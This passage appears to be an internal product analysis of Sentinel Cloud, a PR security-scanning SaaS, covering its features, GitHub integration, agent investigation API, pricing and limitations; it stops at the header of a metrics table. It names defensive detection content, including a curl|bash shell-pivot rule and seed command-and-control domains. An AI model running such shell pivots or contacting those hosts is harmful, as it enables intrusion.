# Sentinel Cloud — Product Intelligence Analysis

> **Source of truth for the Sentinel Cloud product site.** Every claim below is backed by
> code, tests, docs, or measured data in `sentinel-cloud`. Nothing in this document is
> invented; anything inferred is explicitly marked `[INFERENCIA]`; anything not backed by
> evidence is `UNKNOWN`.
>
> - Repo: `C:\Users\sleyt\sentinel-cloud` (branch `main`)
> - Generated: 2026-08-13
> - Scope: Sentinel **Cloud** (the SaaS PR/security analysis product). CLI and Oracle are
>   referenced only where Cloud interacts with them (per `AGENTS.md`: *"Products share
>   intelligence, not identity"*).

## Status legend

| Status | Meaning |
|---|---|
| `IMPLEMENTED` | Code exists, exposed to users, and is exercised (route/test/UI). |
| `PARTIALLY_IMPLEMENTED` | Core path works but a documented/invited capability is missing or degraded. |
| `EXPERIMENTAL` | Code exists but no public UX/evidence of real usage; operational packaging immature. |
| `PLANNED` | Only in docs/roadmap; no code. |
| `NOT_AVAILABLE` | Explicitly absent. |
| `INTERNAL/API` | Exists as internal/API-only surface, no public UX. |
| `UNKNOWN` | No evidence in repo. |

---

# 1. Product definition

Sentinel Cloud answers **"What is wrong with this PR?"** (per `AGENTS.md` "Product Identity"):
a premium, continuously-running PR security analysis pipeline with a dashboard, team
collaboration, deterministic detection, structured evidence, and a closed agent
(Investigation/MCP) surface. It is the **paid** product in a three-product family
(Cloud / CLI / Oracle). `FREE` tier exists as the zero-capability baseline with baseline
scanning always enabled (`src/utils/planFeatures.ts:59-77`).

Key differentiation within the family:
- **Sentinel Cloud** — "What is wrong with this PR?" Premium analysis engine, dashboard, collaboration. Runtime: Sentinel Core + Cloud Runtime.
- **Sentinel CLI** — "Can my AI agent use Sentinel locally?" Free, local, intentionally degraded (LiteScanner, 30 SAST rules).
- **Sentinel Oracle** — "Can an unauthorized merge reach production?" Isolated merge-enforcement server. ENTERPRISE-gated.

---

# 2. Complete product inventory

## 2.1 Security analysis capabilities

| Capability | Status | Evidence |
|---|---|---|
| PR analysis (PR-triggered scan) | `IMPLEMENTED` | `src/app/api/scan/pr/route.ts:19-30` (CSRF + auth + `checkCapability('prScanning')`); worker pipeline `packages/worker/index.js:116-350` |
| Baseline / forensics scan (repo-level) | `IMPLEMENTED` | `src/app/api/forensics/analyze/route.ts`; `baselineScanning` always free (`planFeatures.ts:61`) |
| Remote scan for agents/MCP/CLI | `IMPLEMENTED` | `src/app/api/scan/remote/route.ts:13-37` — rate 10/min, queue depth 16, concurrency 4, timeout 20s |
| Differential analysis (new/resolved/changed findings) | `IMPLEMENTED` | `src/app/api/scan/diff/route.ts:12-46,69-91` + `src/lib/security-diff.ts` |
| Cross-scan correlation (clusters) | `IMPLEMENTED` | `src/app/api/scan/correlate/route.ts:12-42,64-77`; `CorrelatedFindingsPanel.tsx` (cluster types: file_hotspot, type_trend, co_occurrence, persistent, attack_pattern) |
| AST/static code analysis (JS/TS, Go, Python, Rust) | `IMPLEMENTED` | `packages/worker/core/scanner/ast_inspector.js`; `src/core/engine/ast_inspector.js`; tree-sitter deps in `package.json` |
| Malicious code / shell-pivot detection (curl\|bash) | `IMPLEMENTED` (Cloud) | `pr_scanner_service.ts:950` `SHELL_PIVOT` rule risk 10/CRITICAL. NOT in CLI (`COMPARISON.md §1`); Oracle misses it too |
| Secret detection | `PARTIALLY_IMPLEMENTED` | Cloud: entropy-based (Shannon ≥ 3.5) + inline base64 regex (`pr_scanner_service.ts:913-918,955`). CLI has 18+ structured token patterns (ghp_, aws, etc.) that Cloud misses (`COMPARISON.md §3`) |
| Supply-chain intelligence | `IMPLEMENTED` | lockfile_filter.js, config_integrity.js, lifecycle_filter.js, `COMPARISON.md §6` |
| Workflow (CI) analysis | `NOT_AVAILABLE` in Cloud | Oracle has `checkPullRequestTarget()/checkWriteAll()/checkMutableActionRefs()` (`COMPARISON.md §4`); Cloud does not analyze `.github/workflows` beyond generic SAST |
| Typosquatting detection | `IMPLEMENTED` | Damerau-Levenshtein typo detection (`AGENTS.md` Detection Engine; `src/__tests__/engine/typo_squatting.test.ts`; `typo_squatting` signal in `pr_scanner_service` metadata) |
| Capability-graph analysis | `IMPLEMENTED` | `packages/worker/core/scanner/capability_graph.js`; chains like `SYSTEM → EXECUTION` (golden pr12) |
| Risk scoring + verdict | `IMPLEMENTED` | Check-run bands: ≥80 CRITICAL/failure, ≥50 HIGH/failure, ≥20 SUSPICIOUS/neutral, else INFO/success (`check-run-formatter.js`; `outcome.js`) |
| Kill chain correlation (Adaptive Engine) | `IMPLEMENTED` | `confidence_scorer.js`, `trigger_levels.js`, Adaptive findings in golden (`adaptiveEngineFindings`) |
| Confidence / explainability (3 levels) | `IMPLEMENTED` | `PLAN_CAPABILITIES.ENTERPRISE.EXPLAINABILITY_LEVEL=3` (`planFeatures.ts:85`); findings carry `metadata.explainability` |
| Behavioral security contract (16 rules) | `IMPLEMENTED` | `SecurityContractPanel.tsx` `ALL_RULES` (no_eval, no_child_process, no_sockets, no_external_domains, no_hardcoded_secrets, no_chmod, no_prototype_pollution, no_dynamic_require, no_innerHTML, no_process_env_secrets, no_sql_injection, no_unsafe_imports, no_pull_request_target, no_write_all_permissions, no_binary_files, no_large_files); API `src/app/api/security-contract/route.ts` |
| AI-pattern detection | `IMPLEMENTED` | `src/lib/ai-pattern-detector.ts`; settings route `src/app/api/settings/ai-patterns/route.ts` |
| SBOM generation | `IMPLEMENTED` | `SBOMView.tsx` (client-side CycloneDX/SPDX via `generateSBOM`); capability `sbom` in envelope |
| Feedback / calibration loop | `IMPLEMENTED` | `src/app/api/forensics/feedback/route.ts:9-40,52-62` (ownership/admin gate); admin-only calibration ingest `src/app/api/calibration/route.ts:33-60` (Decision Integrity) |
| Report signing (HMAC-SHA256, ENTERPRISE-CERTIFIED) | `IMPLEMENTED` | `src/lib/reportSigning.ts`; featured in `PlanDetailsModal` |
| Cryptographic audit trail (hash chain) | `IMPLEMENTED` | `src/lib/audit.ts:39 createAuditLog`; verify route `src/app/api/admin/audit/verify/route.ts`; GENESIS_BLOCK |
| AES-256-GCM encryption (local data) | `IMPLEMENTED` | `PlanDetailsModal` feature; `src/lib/local-db.ts`/CLI heritage |
| OS Guard shell interception | `NOT_AVAILABLE` (Cloud) | CLI-only (`AGENTS.md` Never Extract: "CLI OS Guard, Integrity Manager, Baseline Management") |
| Sandboxed execution | `PARTIALLY_IMPLEMENTED` | `packages/worker/core/scanner/sandbox.js` Docker `--network none --memory 512m --cpus 0.5`; `SANDBOX_LIMIT=999999` in ENTERPRISE caps; not observed in the standard webhook path |
| Detector taxonomy (core rules) | `IMPLEMENTED` | rules/*.yaml: `malware.yaml`, `secrets.yaml`, `supply-chain.yaml`, `github-actions.yaml`, `python.yaml`, `go.yaml`, `rust.yaml`, `jenkins.yaml`, `gitlab-ci.yaml`, `circlei.yaml`, `sentinel-spec.json` (+`sentinel-spec.default.json`); detectors: `unicode.js` (zero-width, CRITICAL), `entropy.js` (>5.8), `binary.js` (Shannon >7.2, embedded URLs, WASM parser, magic bytes) |

## 2.2 Repository intelligence

- Repo tracking with stable md5-hash-derived `github_id` (`src/app/api/repos/route.ts:31-74`), ownership gate on every scan (`src/lib/repo-ownership.ts`, `repo-scan-scope.ts`).
- Per-repo view: PR cards, findings, kill chain, attack surface grid, security diff/delta, correlated findings, build intelligence, SBOM, security contract (`RepoDetailView.tsx`, `Dashboard.tsx`).
- Historical correlation: per-user `correlation_enabled` setting; compares against up to 10 historical scans (`src/app/api/scan/correlate/route.ts`).
- Guest/team sharing: password-protected share links with PBKDF2 (100k iterations sha512), collaborator management, activity log (`src/lib/access-share.ts`; `src/app/api/access/**`; `ShareAccessModal.tsx`, `CollaboratorsPanel.tsx`). Durations 1d/1w/1m/6m/1y/unlimited; `MAX_SHARE_DURATION_MS` clamp; failed-attempt lockout → 429.
- `ActivityGraph.tsx`: 365-day trends heatmap (`src/app/api/dashboard/trends/route.ts`).

## 2.3 Threat intelligence

- `packages/worker/core/scanner/threat_intel.js`: 6 seed C2 IOCs + URL-pattern heuristics + dynamic IOC overlay + severity reduction for `contextRequired`. Seed domains incl. `sfrclak.com` (Axios 2026), `copayapi.host`, `citationsherbe.at`, `kahabkhj.host` (ua-parser-js), `workers.dev`, `raw.githubusercontent.com`.
- `threat_memory.js`: append-only JSONL + snapshots/500, retention 3 (`EXPERIMENTAL` heritage — signal vault).
- `supply_chain_shield.js` (worker) + `content_intel` (Cloud lib): reputation/lookup.
- Content intelligence: `src/app/api/intelligence/query|match|contribute`, `src/lib/knowledge-engine/*` — lookup ladder `NO_MATCH / OBSERVED / CORROBORATED / MALICIOUS`; contributions stored `verified:false`; rate 10/min.
- `src/app/api/cron/threat-intel/route.ts` — scheduled intel refresh (CRON_SECRET).
- `src/__tests__/engine/threat_intel.test.ts`, `typo_squatting.test.ts` — behavior tests.
- Dedup gap: `AGENTS.md` Phase 1 notes C2 domain lists duplicated across 4 sources (`packages/worker/core/scanner/threat_intel.js`, `src/core/engine/threat_intel.js`, `@sentinel/core-scanner/src/threat_intel.ts`, CLI `supply_chain_shield.ts:30`) — `PLANNED` consolidation.

## 2.4 GitHub integration (exact)

| Capability | Status | Evidence |
|---|---|---|
| GitHub App webhook (`pull_request` opened/synchronized) → auto-scan | `IMPLEMENTED` | `src/app/api/github-app/webhook/route.ts` — HMAC-SHA256 (`x-hub-signature-256`, timingSafeEqual), dedup `repo#sha` (PENDING/PROCESSING/COMPLETED suppress; CANCELLED/FAILED reactivate), `synchronize` uses `cancel_and_create_scan_job` RPC |
| App JWT + installation tokens (RS256) | `IMPLEMENTED` | `src/lib/github-app.ts` |
| Scan priority routing (P0 main/master/production … P2 feature/dependabot) | `IMPLEMENTED` | `src/lib/github-app.ts: determineScanPriority` |
| Billing linkage via installation (`billing_user_id → profiles.tier`) | `IMPLEMENTED` | `src/lib/github-app.ts: storeInstallation`; `packages/worker/billing-context.js:16-42` |
| Post commit-status Check Runs back to PR | `IMPLEMENTED` | `packages/worker/github-check-run.js` (POST/PATCH `/repos/{owner}/{repo}/check-runs`); conclusions via `check-run-formatter.js` |
| PR comments / inline annotations | `NOT_AVAILABLE` | Not found (Check Runs only) |
| Repo listing/import from user's GitHub | `IMPLEMENTED` | `src/app/api/repos/route.ts`; `Dashboard.tsx` calls `https://api.github.com/user/repos` |
| GitHub OAuth login | `IMPLEMENTED` | `src/app/api/auth/login`, `src/app/auth/callback/route.ts` (scopes `repo read:user`) |
| Own CI/CD workflows for this product | `PARTIALLY_IMPLEMENTED` | `.github/workflows/` present (e.g. deploy-worker for Railway); scanner CI workflows ship as templates (`packages/worker/core/scanner/workflow/sentinel-xray.js`, `sentinel-sandbox.yml`) |

## 2.5 Investigation Gateway (agent/LLM surface)

Full detail in `docs/security/investigation_gateway_v0_design.md`, `investigation_gateway_threat_model.md`, `investigation_api_operations.md`.

- Entry: `POST /api/investigation/query` (`src/app/api/investigation/query/route.ts:24-32`) — Bearer → `resolveInvestigationPrincipal` → `LOCAL_INVESTIGATOR` via the same `api_tokens` authority → `dispatchInvestigationOp`; un-resolvable caller → 403 (fail-closed).
- **Closed registry: exactly 5 read-only operations** (`src/lib/investigation/registry.ts`):

| Op | Code | Class | Sensitive |
|---|---|---|---|
| `computeCustomerMetrics` | INV-01 | contract | SENSITIVE (`registry.ts:57-58`) |
| `computeCustomerTrends` | INV-02 | contract | SENSITIVE (`:66-67`) |
| `listIncidents` | INV-05 | INTERNAL | no (`:75-76`) |
| `getIncidentDetail` | INV-08 | contract | SENSITIVE (`:84-85`) |
| `reputationLookup` | INV-09 | INTERNAL | no (`:93-94`) |

- Gate pipeline (dispatch order, `registry.ts:6-28`): contract lookup → input allowlist → required fields → SQL marker scan (`SQL_MARKERS` :117) → admin gate (`isAdmin(null, subjectId)` :423) → plan gate (`getEffectivePlan` :427; FREE → 403 :429-431) → capability `apiAccess` (:432-434) → semantic execution → secret redaction (`SECRET_PATTERNS`, `sanitizeDeep`) → session budget (429 key=tokenId) → audit chaining (`INVESTIGATION_QUERY` action, resource_type SYSTEM, :470-507).
- Sessions: `src/lib/investigation/session.ts` — `DEFAULT_SESSION_LIMITS` (50 operations / 500 results / 1,000,000 bytes / 10 node-depth) `:42-46`; denial order SENSITIVE→OPERATIONS→RESULTS→BYTES `:76-85`; persisted upsert in `session_store.ts` (re-check on save `:69-72`).
- MCP adapter (`src/lib/investigation/adapter/*`): stdio MCP server, protocol `2025-03-26`, name/version `0.1.0` (`server.ts:20-22`), exactly the 5 frozen tools (`contract.ts ADAPTER_TOOLS`), local arg allowlist fails before network (`contract.ts:80`), forwards to Cloud with bearer (`transport.ts:35`), 503 `REMOTE_ERROR` mapping.
- Operational packaging: `EXPERIMENTAL` — launched via `npx tsx src/lib/investigation/adapter/main.ts`; `tsx` is not a direct devDependency (transitive via vitest, `package-lock.json:11491`).
- Tests: 76 `it(` blocks across 10 investigation test files (`src/__tests__/investigation/**`), incl. gateway_security, entitlement_gate, audit_trail, adversarial_hardening, adversarial_e2e, adapter_mcp.
- Known doc/code contradiction (per ops spec `investigation_api_operations.md:56-57` vs `registry.ts`): family table labels all `security.*` "SENSITIVE (metadata only)", but per-op contracts classify `list_incidents`/`reputation_lookup` as COMMUNITY while registry marks them `INTERNAL`. Practical effect: `maxTier` is never consulted in projection. Impact: low; inconsistent labeling.

## 2.6 Billing / plans / entitlements

- **Single paid plan: ENTERPRISE $789.99/month** (`src/utils/planFeatures.ts:45-55`); `FREE` = zero capabilities except `baselineScanning` (`:59-77`). `PLAN_ORDER=['ENTERPRISE']` (`:57`).
- ENTERPRISE caps (`:79-99`): `MAX_REPOS 9999`, `API_REQUESTS_PER_MONTH 100000`, `RETENTION_DAYS 365`, `MAX_COLLABORATORS 9999`, `MAX_SHARE_DURATION_MS 365d`, `SANDBOX_LIMIT 999999`, `MAX_BASELINE_FILES 1000`, `ORCHESTRATOR_TIER full`, `EDS_MODE oracle`, `EXPLAINABILITY_LEVEL 3`.
- Legacy names (`PRO`, `PRO_QUANTUM`, `QUANTUM`) normalize to ENTERPRISE (`packages/worker/plan-gate.js:29`; `src/lib/db/stores/profile-store.ts:11-16`). Historical three-plan pricing ($39.99/$79.99/$789.99) was collapsed in commit `5267909` and survives only in legacy docs (`INFORME_SAAS.md:31`, `SCALABILITY_REPORT.md:259-292`).
- Provider: **PayPal Subscriptions v1**. `PLAN_IDS = { ENTERPRISE: process.env.PAYPAL_ENTERPRISE_PLAN_ID }` (`src/app/api/billing/change-plan/route.ts:15-17`). Webhook signature `PAYPAL_WEBHOOK_ID`; idempotency via `claim_webhook_event/finish_webhook_event` (`src/lib/billing/webhook-idempotency.ts`); cron locks `acquireCronLock/releaseCronLock` (`cron-lock.ts`); reconciliation cron polls PayPal (`KEEP_STATUSES = APPROVAL_PENDING/APPROVED/ACTIVE`); downgrades cron applies `scheduled_tier` at period end; C-8 does not optimistically set tier (waits for ACTIVATED webhook); admin tier change requires `confirmationEmail` re-auth.
- Enforcement per surface: Cloud routes via `checkCapability(subjectId, capability)` (admin bypass first, `plan-gate.ts:142-144`); worker via `resolveWorkerCapabilities` + `isScanEnabled` (BASELINE always allowed; PR scans require paid); Investigation via `getEffectivePlan` + `apiAccess`; CLI/token via capability envelope (`/api/auth/capabilities`).
- Usage metering: `src/lib/usage-meter.ts` — `SCAN_LIMITS = { FREE: 10, ENTERPRISE: 999999 }` daily; `checkApiQuota` uses `API_REQUESTS_PER_MONTH`.
- A test-enforced whitelist (`src/__tests__/billing/capability-literals.test.ts:29-36`) forces authorization through `getCapabilities()` flags rather than plan-name comparisons; only 6 files may reference raw plan names.
- **No public self-serve pricing tiers beyond ENTERPRISE.** No `plans`/`tiers`/`entitlements` tables — `profiles.tier` is the single column; entitlements are derived in code.

## 2.7 Admin tooling (`INTERNAL`)

`/admin` UI + routes (`stats`, `users`, `users/[id]` tier change, `audit`, `audit/verify`, `content-intel-stats`, `content-intel-dashboard`, `api-tokens`, `api-tokens/[id]`) — admin gated via `isAdmin(email, subjectId)` (`src/lib/admin.ts`). Known code issue comment: `gate.ok` bug in `src/app/api/admin/api-tokens/route.ts:29-31` (`INTERNAL/API`).

## 2.8 Product surfaces

| Surface | Product | Status |
|---|---|---|
| Web dashboard (`/dashboard`, `/dashboard/repo/[id]`) | Cloud | `IMPLEMENTED` |
| Landing + pricing (`/`, `/cli`, `/sentinel-oracle`) | Marketing | `IMPLEMENTED` (Cloud page: **MISSING** — see §16) |
| Guest share landing (`/guest/[token]`, `/guest/[token]/repo/[repoId]`) | Cloud | `IMPLEMENTED` |
| Settings (`/settings`), Admin (`/admin`) | Cloud | `IMPLEMENTED` |
| REST API (`/api/**`, 55 route files) | Cloud | `IMPLEMENTED` |
| Investigation API + MCP adapter | Cloud | `IMPLEMENTED`/`EXPERIMENTAL` |
| CLI (`src/cli/*`, `sentinel` bin) | CLI product | separate |
| Oracle server (`sentinel-oracle`) | Oracle product | separate |
| Worker (Railway `packages/worker`) | Cloud infra | `PARTIALLY_IMPLEMENTED` (deploy blocked: Railway trial expired; needs `RAILWAY_TOKEN`) |

---

# 3. User journey

```
Developer pushes PR / opens PR on a tracked GitHub repo
   ↓  (GitHub App webhook, HMAC-verified)
Sentinel Cloud enqueues scan job (dedup by repo#sha)
   ↓  (worker lease: claim_pending_job, heartbeat 30s, 2-min lease)
Checkout PR head → run PRScannerService (+ baseline on merge)
   ↓  (deterministic detection, scoring, verdict)
Post GitHub Check Run (failure/neutral/success by risk band)
   ↓  + persist scan_jobs + findings + intelligence events
Developer sees PR check + dashboard/repo view: findings, kill chain,
attack surface, security diff, correlated clusters, SBOM, contract
   ↓
Human review → feedback labeling (ground truth) → share link w/ team
   ↓  (or)
Agent/LLM: API token → Investigation Gateway (5 read-only ops, audited,
budgeted) → structured evidence → decision
```

- **Input**: GitHub App push/PR webhook, or explicit scan (PR/baseline/remote/diff) with ownership.
- **Processing**: checkout → clone → capability-graph + rule scan → scoring → correlation → verdict → persistence.
- **Output**: GitHub Check Run + structured findings JSON + dashboard (reports, kill chain, SBOM, contract, trends).
- **Action**: human merge/remediate; agent decision; team share; feedback loop.

---

# 4. Features vs value

Structured per feature (Status / What / Input / Output / Who / Problem / Why / Limitations / Evidence). Full matrix in §17.B; a representative sample:

### PR Security Analysis
- **Status**: `IMPLEMENTED`
- **What**: Auto-scan every PR of a tracked repo; produce findings, severity, risk score, verdict.
- **Input**: `pull_request` webhook (opened/synchronized), or manual `/api/scan/pr`.
- **Output**: Check Run + structured findings (type/file/line/severity/risk/snippet/explainability).
- **Who**: Development & security engineers, DevSecOps, AI-coding teams.
- **Problem solved**: malicious/risky code entering via PRs — the dominant supply-chain vector.
- **Why it matters**: deterministic, runs in CI automatically, no human opens it.
- **Limitations**: `prScanning` requires paid tier; FREE only gets baselines (10/day).
- **Evidence**: `github-app/webhook/route.ts`; `pr_scanner_service.ts:935`; golden corpus `scripts/validation/golden/*`.

### Investigation Gateway
- **Status**: `IMPLEMENTED` (MCP packaging `EXPERIMENTAL`)
- **What**: Closed set of 5 read-only intelligence operations for authorized agents/LLMs.
- **Input**: Bearer API token (`sntl_*`), operation name + allowlisted args.
- **Output**: Structured, secret-redacted, budget-limited, audited JSON.
- **Who**: AI coding agents, MCP clients, security tooling.
- **Problem solved**: give agents secure, gated, auditable access to intelligence without exposing the DB or arbitrary SQL.
- **Why it matters**: turns Cloud into agent infrastructure (see §9).
- **Limitations**: only 5 ops; FREE denied; per-token session budgets; ops are read-only.
- **Evidence**: `src/lib/investigation/registry.ts:402-507`; `docs/security/investigation_api_operations.md`.

### Threat intelligence lookup/contribute
- **Status**: `IMPLEMENTED`
- **Input**: content hash / IOC / dependency signature (identity = `sha256(ecosystem/package@version)`).
- **Output**: ladder `NO_MATCH/OBSERVED/CORROBORATED/MALICIOUS`; contribution accepted as `verified:false`.
- **Why it matters**: shared signal across tenants (`content_intel`), feeds detection confidence.
- **Limitations**: contributions unverified by default; rate 10/min; seeds only 6 C2 IOCs.
- **Evidence**: `intelligence/match/route.ts:13-39`, `intelligence/contribute/route.ts`, `threat_intel.js`.

### Baseline & forensics
- **Status**: `IMPLEMENTED`
- **What**: full-repo baseline scan; forensic delete/feedback; SPL playbook editor.
- **Why it matters**: post-merge monitoring + labeled ground truth (feedback → calibration).
- **Evidence**: `forensics/analyze|delete|feedback` routes; `ForensicTerminal.tsx`.

### Team collaboration (share links)
- **Status**: `IMPLEMENTED`
- **What**: password-protected shares with PBKDF2, collaborator roles, activity log, duration clamps, lockout.
- **Why it matters**: evidence sharing with external maintainers/auditors without giving them an account.
- **Evidence**: `src/lib/access-share.ts`; `src/app/api/access/**`.

---

# 5. Product surface ownership (Cloud vs external)

| Surface | Owner |
|---|---|
| Web UI, REST API, Investigation API, MCP adapter, billing, GitHub App | **Cloud** |
| `sentinel` CLI binary, OS Guard, local Signal Vault | **CLI** (external product) |
| Oracle server, merge enforcement | **Oracle** (external product) |
| Supabase (auth, mirror DB, RLS), PayPal, Upstash Redis, Sentry, Vercel, Railway | **Infrastructure (external)** |

---

# 6. Plans / entitlements (public truth)

- Tiers: `FREE`, `ENTERPRISE` (only sellable). Legacy `PRO/PRO_QUANTUM/QUANTUM` → ENTERPRISE.
- FREE: baseline scans 10/day (`usage-meter.ts:35-38`), zero API requests, zero PR scans, zero investigations.
- ENTERPRISE ($789.99/mo, PayPal): full caps (see §2.6). **This is the only published price**; no other pricing exists in code.
- Roles: `tier` (billing) vs `role` (identity) — admins bypass gates (`plan-gate.ts:142-144`); principals: `SUPABASE` / `PAYPAL` / `LOCAL_INVESTIGATOR`.
- Pre-release lock: `RELEASE_DATE = 2026-06-10T12:00:00-06:00` (`LandingPage.tsx:21-22`), before which `isPreRelease` gates purchasing.

---

# 7. Security as a value proposition

> Distinction: **product security** (how the product is protected) vs **security features sold to customers**. Both are listed; the former is infrastructure, the latter is the product.

**Product security (infrastructure, mostly internal)**:
- AuthN: Supabase OAuth (GitHub/PayPal); bearer API tokens `sntl_` + 32 random bytes, **only sha256 persisted**, expiry, scopes `["consumer"]` (`src/lib/auth/api-tokens.ts:71-94`).
- AuthZ: ownership gates on scans/findings/repos (`repo-ownership.ts`); admin re-auth for tier changes; capability flags, never plan names (`capability-literals.test.ts`).
- Rate limiting: Upstash + per-route limits (default `/api` 60/min, `middleware.ts:94-104`); investigation budget per token; share-password lockout → 429.
- CSRF: in-memory tokens, 1h expiry, origin allowlist (`src/lib/csrf.ts`).
- WAF + IP block + brute-force protection + security headers (`src/middleware.ts`).
- Secrets: env-based, `.env.example` only; no committed secrets (gitleaks config present).
- Audit: tamper-evident SHA-256 chain (`audit.ts`), SYSTEM resource for investigation ops.
- Fail-closed: investigation 403 on unresolvable principal; scan `scan_degraded` flag; verdict band fail-closed conclusion.

**Security features for customers**:
- Cryptographic audit trail (hash chain, GENESIS_BLOCK), HMAC report signing (ENTERPRISE-CERTIFIED vs COMMUNITY-UNVERIFIED), AES-256-GCM local data, sandboxed execution (Docker `--network none`), guest share with PBKDF2 + revocation, security contract (16 rules), evidence hierarchy (Tier 1 Sentinel output outranks Tier 4 model reasoning — `CLIPage.tsx`).

---

# 8. Differentiation

| Capability | Sentinel Cloud | GitHub tooling | Traditional SAST | Generic LLM |
|---|---|---|---|---|
| PR auto-scan + Check Run | ✅ | ✅ (CodeQL) | ✅ | ❌ |
| Malicious-code intent (curl\|bash, prototype pollution, kill chain) | ✅ | partial | ❌ | ✅ (variable) |
| Deterministic, reproducible detection | ✅ | ✅ | ✅ | ❌ (probabilistic) |
| Kill chain / capability-graph correlation | ✅ | ❌ | ❌ | partial |
| Cross-scan historical correlation | ✅ | ❌ | ❌ | ❌ |
| Threat intel shared corpus + contribution | ✅ | partial | partial | ❌ |
| Agent/MCP Investigation surface | ✅ | API (REST) | API | ❌ |
| Audit trail / report signing | ✅ | ❌ | partial | ❌ |
| Team guest sharing (password links) | ✅ | ❌ | ❌ | ❌ |
| CI/workflow-analysis depth | ❌ (Oracle) | ✅ | ✅ | partial |
| Structured secret patterns (ghp_, AWS) | ❌ (CLI better) | ✅ | ✅ | ✅ |
| **Zero false positives on benign control** | ✅ (PR #99: 0) | UNKNOWN | UNKNOWN | UNKNOWN |
| Detection latency per PR | **~2–8 ms** | seconds–minutes | seconds–minutes | seconds + tokens |

*Cells marked UNKNOWN were not measured. Comparison is capability-based, not a throughput benchmark.*

**Differentiators verified against competitors**: shell-pivot detection that Oracle misses entirely (PR #9 → Oracle 0 findings, Cloud CRITICAL, `COMPARISON.md §1`), kill-chain correlation, agent/MCP surface, audit/signing, deterministic recall at ms latency.

---

# 9. LLM + Sentinel (the honest framing)

Sentinel does not replace an LLM. It is a **deterministic intelligence layer that runs before an LLM/agent must reason**:

```
Repo / PR
   → Sentinel: ingest → detect → normalize → score → correlate → structured evidence
   → Human or Agent/LLM reasons ONLY about structured findings
```

Real roles (evidence-grounded):
- **Evidence extraction layer** — `IMPLEMENTED`. Findings carry file/line/severity/risk/snippet/explainability.
- **Risk filtering layer** — `IMPLEMENTED`. Verdict bands gate merges in CI.
- **Investigation backend / agent tool backend** — `IMPLEMENTED` (5 read-only ops), MCP `EXPERIMENTAL`.
- **Repository/security intelligence layer** — `IMPLEMENTED` (content_intel, threat_memory).
- **Historical memory** — `PARTIALLY_IMPLEMENTED` (per-repo correlation over 10 scans; threat_memory is CLI-local; author-baseline provider not observed in the webhook path).
- **Replacement for model reasoning** — `NOT_AVAILABLE` / intentionally NOT the goal (`AGENTS.md`: products share intelligence, not identity).

Measured framing (see §14 for full numbers): on a 7.5 KB malicious corpus, Sentinel produced 23/23/1/5/6/0 findings in **~2–8 ms/PR** with **100% PR-level malicious recall** and **0 findings on the benign control**. A frontier LLM achieves the same recall on this corpus but pays per-token latency/cost per analysis and is probabilistic; Sentinel is deterministic, auditable, and CI-native. The tradeoff the product makes is **noise**: Sentinel emits many LOW/MEDIUM capability signals alongside the critical ones.

---

# 10. Investigation / agent product

- What an agent can ask: the 5 operations (metrics, trends, incident list/detail, reputation lookup) — read-only, allowlisted inputs, secret-redacted.
- What it cannot ask: arbitrary SQL, anything outside the registry, writes, non-allowlisted args (local allowlist in MCP contract fails before network).
- AuthN: `sntl_*` bearer token (hash-only persisted, expiry, scopes).
- Limits: per-token session budgets (50 ops / 500 results / 1 MB / depth 10); FREE denied; rate limit 60/min default.
- Audit: every op chained into the tamper-evident audit log (`INVESTIGATION_QUERY`, SYSTEM resource).
- Blast radius: no arbitrary access, ownership/principal typed, fail-closed 403.
- **Value**: a safe, auditable way to let AI coding agents consume Sentinel intelligence.

---

# 11. Ideal customer profile

*Potential personas, derived from capabilities (no claim of existing customers).*

| Persona | Pain | Relevant capabilities | Expected value | Limitation |
|---|---|---|---|---|
| Individual developer (OSS) | malicious PRs in OSS | FREE baselines, share links | cheap monitoring | no PR scan on FREE |
| Security engineer | supply-chain code in CI | PR auto-scan, kill chain, audit, calibration | deterministic CI gate | CI/workflow rules live in Oracle |
| DevSecOps / platform team | reviewing every PR by hand | Check Run + verdict bands + dashboard | merge gating automation | single ENTERPRISE price point |
| AI-coding-agent team | agents writing risky code | Investigation Gateway + MCP + capability envelope | agent-native evidence | only 5 ops; needs ENTERPRISE |
| Auditors/compliance | prove what was scanned | audit chain, report signing, guest shares | tamper-evident evidence | no compliance docs in repo |

---

# 12. Jobs To Be Done

- When I open/update a PR on a tracked repo, I want it automatically scanned and gated, so that malicious code never merges unnoticed.
- When I review a risky diff, I want evidence (file/line/severity/explainability), so that I can decide without re-reading everything.
- When an AI agent writes code, I want it to pull only authorized, audited intelligence, so that it can't exfiltrate or run arbitrary queries.
- When I share a report with a maintainer/auditor, I want a revocable password-protected link, so that they see evidence without an account.
- When I want to know what's wrong with my repo over time, I want trends and correlated clusters, so that I can prioritize.

---

# 13. Limitations (do-not-claim list)

1. **Not a workflow/CI analyzer** — `.github/workflows` rules (`pull_request_target`, mutable refs, secrets-in-env) exist in **Oracle**, not Cloud (`COMPARISON.md §4`).
2. **No structured secret patterns** — Cloud uses entropy/base64 only; misses `ghp_*`/AWS-pattern tokens that CLI finds (`COMPARISON.md §3`).
3. **No PR comments / inline annotations** — Check Runs only.
4. **No full repo-context scan on every PR** — detection runs on the patch (`analyzeFilePatch`); full supply-chain/lockfile analysis only via `scanPR()` path, not exercised in the golden benchmark.
5. **Risk scoring quirks** — PR #10 scored risk 48 despite 3 CRITICAL findings; bands and score may understate multi-CRITICAL diffs.
6. **Deployed arbitration is a simplified numeric stub** — full Bayesian scoring machinery exists but is not the deployed path (`packages/worker/core/scanner/risk_orchestrator.js:10-13`).
7. **Investigation ops are only 5 and read-only** — no write, no arbitrary query, FREE denied.
8. **MCP packaging is `EXPERIMENTAL`** — `tsx` not a direct dep; launched via npx.
9. **Doc/code contradictions exist** — e.g. sensitive-family labeling (see §2.5); `docs/design` describe 4-hourly crons while `vercel.json` is daily (Vercel Hobby).
10. **i18n incomplete** — mixed Spanish/English UI strings.
11. **No public pricing tiers** beyond a single ENTERPRISE plan; legacy docs still show removed plans.
12. **Worker deploy blocked** — Railway trial expired; no `RAILWAY_TOKEN` secret; no live worker in production.
13. **Deployment/ops gaps** — `/api/scan/remote` concurrency/timeout limits; no `/api/billing/sync` route (ADR-0011 references one).
14. **Known code bugs** — `gate.ok` comment in admin api-tokens route; `forensics/delete` uses service-role client in a route.
15. **Telemetry is opt-in and fail-silent** (`telemetry.js`), not a product feature.
16. **No evidence of multi-tenant scale** — production telemetry shows 1 user, 2 repos, 83 findings (see §15).
17. **No published benchmark vs frontier AI existed** in the repo prior to this analysis (§14 adds one).

---

# 14. Product metrics (what Sentinel can measure today)

| Metric | Meaning | Where generated | Where stored | Where displayed |
|---|---|---|---|---|
